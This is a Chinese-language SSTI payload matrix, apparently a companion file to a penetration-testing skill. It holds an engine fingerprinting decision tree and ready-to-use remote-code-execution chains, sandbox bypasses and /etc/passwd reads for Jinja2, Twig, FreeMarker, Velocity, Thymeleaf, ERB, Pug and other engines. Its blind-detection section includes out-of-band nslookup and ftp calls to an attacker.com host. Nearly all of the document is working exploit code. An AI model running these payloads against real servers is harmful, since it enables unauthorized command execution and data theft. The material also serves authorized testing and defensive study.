# ENGINE_PAYLOADS.md — 扩展 SSTI 指纹识别与载荷矩阵

> [SKILL.md](./SKILL.md) 的配套文档。包含各引擎的具体载荷、指纹探测方法以及盲注 SSTI 检测技术。
## 1. 引擎指纹识别决策树

```text
发送：{{7*7}}
├── 49 → Jinja2 还是 Twig？
│   └── 发送：{{7*'7'}}
│       ├── 7777777 → Jinja2（Python 字符串乘法）
│       └── 49      → Twig（PHP 数值转换）
├── {{7*7}}（原样输出）→ 不是 Jinja2/Twig，试试其他
│   └── 发送：${7*7}
│       ├── 49 → FreeMarker、Velocity 还是 EL？
│       │   └── 发送：${class.getClass()}
│       │       ├── 成功 → Velocity
│       │       └── 报错 → 发送：<#assign x=1>${x}
│       │           ├── 1     → FreeMarker
│       │           └── 报错 → Java EL / Thymeleaf
│       └── ${7*7}（原样输出）→ 试试 #{7*7}、<%= 7*7 %>、{7*7}
│           ├── #{7*7} → 49 → Pug/Jade 或 Ruby 插值
│           ├── <%= 7*7 %> → 49 → ERB（Ruby）或 EJS（Node.js）
│           └── {7*7} → 49 → Smarty（PHP）
└── 报错/500 → 检查错误信息中的引擎名称（堆栈跟踪指纹）
```## 2. JINJA2（PYTHON）

### 信息泄露

```python
{{config}}
{{config.items()}}
{{request.environ}}
{{request.application.__globals__}}
{{self.__dict__}}
{{[].__class__.__base__.__subclasses__()}}
```

### RCE 链

```python
# 经 config 的 globals
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# 经 lipsum（Flask 内建）
{{lipsum.__globals__.os.popen('id').read()}}

# 经 cycler
{{cycler.__init__.__globals__.os.popen('id').read()}}

# 经 joiner
{{joiner.__init__.__globals__.os.popen('id').read()}}

# 经 namespace
{{namespace.__init__.__globals__.os.popen('id').read()}}

# 经 builtins 中的 __import__
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# MRO 子类遍历（通用，不依赖 Flask）
# 步骤 1：查找 Popen 类的索引
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'Popen' in c.__name__ %}{{loop.index0}}{% endif %}
{% endfor %}
# 步骤 2：执行（把 INDEX 替换为实际索引）
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate()[0]}}
```

### 当 `_` 被屏蔽时的沙箱绕过

```python
{{request|attr('\x5f\x5fclass\x5f\x5f')}}
{{''['\x5f\x5fclass\x5f\x5f']}}
{{config|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')}}

# 通过 request.args 夹带被屏蔽的关键字
{{request.args.x.__class__}}&x=1
# 通过 request.cookies
{{request.cookies.get('\x5f\x5fclass\x5f\x5f')}}
```

### 当 `.` 被屏蔽时的沙箱绕过

```python
{{config["SECRET_KEY"]}}
{{""["__class__"]["__mro__"][1]}}
{{() | attr("__class__")}}
```## 3. TWIG（PHP）

### 信息泄露

```twig
{{_self}}
{{_self.env}}
{{_context}}
{{app.request.server.all|join(',')}}
{{app.request.cookies.all|join(',')}}
```

### RCE 链

```twig
{# Twig 1.x #}
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

{# Twig 1.x —— system() #}
{{_self.env.registerUndefinedFilterCallback("system")}}
{{_self.env.getFilter("id")}}

{# Twig 2.x/3.x 经 filter map #}
{{['id']|map('system')|join}}
{{['id']|filter('system')}}
{{['cat /etc/passwd']|map('exec')|join}}

{# Twig 2.x —— 用 passthru 配合 reduce #}
{{[0]|reduce('system','id')}}

{# Twig —— 用 setCache 实现远程包含（Twig 1.x） #}
{{_self.env.setCache("ftp://attacker.com/")}}
{{_self.env.loadTemplate("shell")}}
```## 4. FREEMARKER（JAVA）

### 通过 Execute 实现 RCE

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>
${ex("id")}
${ex("cat /etc/passwd")}
```

### 通过 ObjectConstructor 实现 RCE

```freemarker
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>
<#assign br=ob("java.io.BufferedReader",
  ob("java.io.InputStreamReader",
    ob("java.lang.ProcessBuilder",["id"]).start().getInputStream()))>
${br.readLine()}
```

### 通过 JythonRuntime 实现 RCE（若可用 Jython）

```freemarker
<#assign jr="freemarker.template.utility.JythonRuntime"?new()>
<@jr>import os; os.system("id")</@jr>
```

### 文件读取

```freemarker
<#assign file=object("java.io.File","/etc/passwd")>
<#assign reader=object("java.util.Scanner",file)>
${reader.useDelimiter("\\A").next()}
```## 5. VELOCITY（JAVA）

### RCE 链

```velocity
#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
#set($ex=$rt.getRuntime().exec('id'))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$chr.toChars($out.read())#end
```

### 通过 ClassTool 的替代写法

```velocity
#set($proc=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
#set($reader=$class.inspect("java.io.BufferedReader").type.getDeclaredConstructor(
  $class.inspect("java.io.Reader").type).newInstance(
  $class.inspect("java.io.InputStreamReader").type.getDeclaredConstructor(
    $class.inspect("java.io.InputStream").type).newInstance($proc.getInputStream())))
$reader.readLine()
```## 6. PEBBLE（JAVA）

```pebble
{% set cmd = 'id' %}
{% set bytes = (1).TYPE
    .forName('java.lang.Runtime')
    .methods[6]
    .invoke(null,null)
    .exec(cmd)
    .inputStream
    .readAllBytes() %}
{{ (1).TYPE.forName('java.lang.String')
    .getDeclaredConstructors()[0]
    .newInstance(([bytes]) ) }}
```

替代写法（更短）：
```pebble
{{ (1).TYPE.forName("java.lang.Runtime").methods[6].invoke(null,null).exec("id") }}
```## 7. MAKO（PYTHON）

```mako
${self.module.cache.util.os.popen('id').read()}
```

替代链：
```mako
<%
  import os
  x = os.popen('id').read()
%>
${x}

<%
  import subprocess
  x = subprocess.check_output(['id'])
%>
${x}
```

Mako 会直接在 `<% %>` 块中执行 Python 代码 —— 没有沙箱需要逃逸。
## 8. SLIM（RUBY）

```slim
#{`id`}
#{ system('id') }
#{ IO.popen('id').read }
#{ File.read('/etc/passwd') }
```

Slim 与 Haml 支持在 `#{ }` 块中做 Ruby 插值 —— 与 ERB 的 `<%= %>` 相同：
```slim
= `id`
= system('whoami')
```## 9. HANDLEBARS（NODE.JS）

Handlebars 按设计是"无逻辑"的，但原型污染或 helper 注册可实现 RCE：

### 通过 constructor 访问实现 RCE

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').execSync('id')"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

### 信息泄露

```handlebars
{{this}}
{{this.constructor}}
{{#each this}}{{@key}}: {{this}}{{/each}}
```## 10. THYMELEAF（JAVA / SPRING）

### 基于 SpEL 的 RCE

```java
// 在片段选择器上下文中
__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x

// 带输出捕获
__${T(org.apache.commons.io.IOUtils).toString(
  T(java.lang.Runtime).getRuntime().exec(
    new String[]{"/bin/sh","-c","id"}).getInputStream()
)}__::.x

// 在 th:text 或 th:utext 属性中
${T(java.lang.Runtime).getRuntime().exec('id')}

// 基于 URL 的注入（Spring 视图名解析）
GET /doc/__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x
```

### 预处理表达式 `__${...}__`

Thymeleaf 会在模板渲染前预处理 `__${expr}__` —— 当视图名受用户控制时，这是主要的注入向量。

### 通过 SpEL 读取文件

```java
${T(java.nio.file.Files).readString(T(java.nio.file.Path).of('/etc/passwd'))}
```## 11. SMARTY（PHP）

```smarty
{system('id')}
{exec('id')}
{passthru('id')}
{php}system('id');{/php}

{# Smarty 3.x —— {php} 标签默认禁用，改用： #}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system('id');?>",self::clearConfig())}

{# 信息泄露 #}
{$smarty.version}
{$smarty.template}
{$smarty.server.SERVER_NAME}
```## 12. ERB（RUBY）

```erb
<%= system('id') %>
<%= `id` %>
<%= exec('id') %>
<%= IO.popen('id').read %>
<%= open('|id').read %>
<%= %x(id) %>
<%= File.read('/etc/passwd') %>
<%= Dir.entries('/') %>
```

ERB 没有沙箱 —— 任意 Ruby 代码都会直接执行。
## 13. JADE / PUG（NODE.JS）

```pug
#{root.process.mainModule.require('child_process').execSync('id')}

- var x = root.process.mainModule.require('child_process').execSync('id').toString()
p= x

#{global.process.mainModule.require('child_process').execSync('id').toString()}
```

### 文件读取

```pug
- var fs = root.process.mainModule.require('fs')
p= fs.readFileSync('/etc/passwd','utf8')
```## 14. 盲注 SSTI 检测

当模板输出没有直接显示在响应中时：

### 基于时间

```text
# Jinja2
{{range(10000000)|list}}                    → CPU 飙高 / 响应变慢
{{''.__class__.__mro__[1].__subclasses__()[INDEX]('sleep 5',shell=True)}}

# Twig
{{['sleep 5']|map('system')}}

# FreeMarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("sleep 5")}

# Velocity
#set($x=''.class.forName('java.lang.Runtime').getRuntime().exec('sleep 5'))

# ERB
<%= sleep(5) %>

# Smarty
{system('sleep 5')}
```

比较响应时间：基线与载荷的差异。相差 5 秒以上 = 确认存在盲注 SSTI。

### 基于 DNS（OOB）

```text
# Jinja2
{{lipsum.__globals__.os.popen('nslookup TOKEN.attacker.com').read()}}

# Twig
{{['nslookup TOKEN.attacker.com']|map('system')}}

# FreeMarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("nslookup TOKEN.attacker.com")}

# ERB
<%= `nslookup TOKEN.attacker.com` %>

# Pug/Jade
#{root.process.mainModule.require('child_process').execSync('nslookup TOKEN.attacker.com')}
```

Burp Collaborator / interactsh 收到 DNS 命中 = 确认存在可 RCE 的盲注 SSTI。

### 基于报错的指纹识别

人为制造解析错误 —— 错误信息或堆栈跟踪通常会暴露引擎名称：

```text
${{<%[%'"}}%\.
```

不同引擎的解析错误：
- `jinja2.exceptions.TemplateSyntaxError` → Jinja2
- `Twig\Error\SyntaxError` → Twig
- `freemarker.core.ParseException` → FreeMarker
- `org.apache.velocity.exception.ParseErrorException` → Velocity
- 带 Pug 堆栈的 `SyntaxError` → Pug/Jade
